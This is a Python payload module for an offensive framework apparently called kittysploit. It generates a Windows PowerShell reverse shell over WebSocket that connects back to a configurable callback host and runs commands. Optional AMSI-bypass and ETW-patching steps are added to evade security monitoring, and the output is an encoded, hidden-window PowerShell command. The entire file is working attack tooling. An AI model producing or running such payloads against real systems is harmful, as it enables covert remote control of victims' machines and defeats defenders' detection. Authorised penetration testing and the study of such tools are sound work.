from kittysploit import *
import base64

from lib.c2.websocket_shell_agent import build_powershell_websocket_shell_agent


class Module(Payload):

	CLIENT_LANGUAGE = "powershell"

	__info__ = {
		"name": "PowerShell Reverse WebSocket Shell",
		"description": "Connect back over WebSocket (.NET ClientWebSocket) and run commands",
		"category": PayloadCategory.CMD,
		"arch": Arch.OTHER,
		"platform": Platform.WINDOWS,
		"listener": "listeners/web/websocket",
		"handler": Handler.REVERSE,
		"session_type": SessionType.WEBSOCKET,
	}

	lhost = OptString("127.0.0.1", "Callback host", True)
	lport = OptPort(8765, "Callback WebSocket port", True)
	path = OptString("/ws", "WebSocket path", False)
	use_ssl = OptBool(False, "Use wss://", False)
	bypass_amsi = OptBool(False, "Prepend AMSI bypass", False, True)
	patch_etw = OptBool(False, "Patch EtwEventWrite", False, True)

	def _build_script(self) -> str:
		return build_powershell_websocket_shell_agent(
			str(self.lhost),
			int(self.lport),
			path=str(self.path or "/ws"),
			use_ssl=bool(self.use_ssl),
			persistent=False,
		)

	def generate(self):
		from lib.c2.stager_evasion import powershell_prelude

		script = powershell_prelude(
			bypass_amsi=bool(self.bypass_amsi),
			patch_etw=bool(self.patch_etw),
		) + self._build_script()
		return self._encode_powershell_command(script, window_style="hidden")
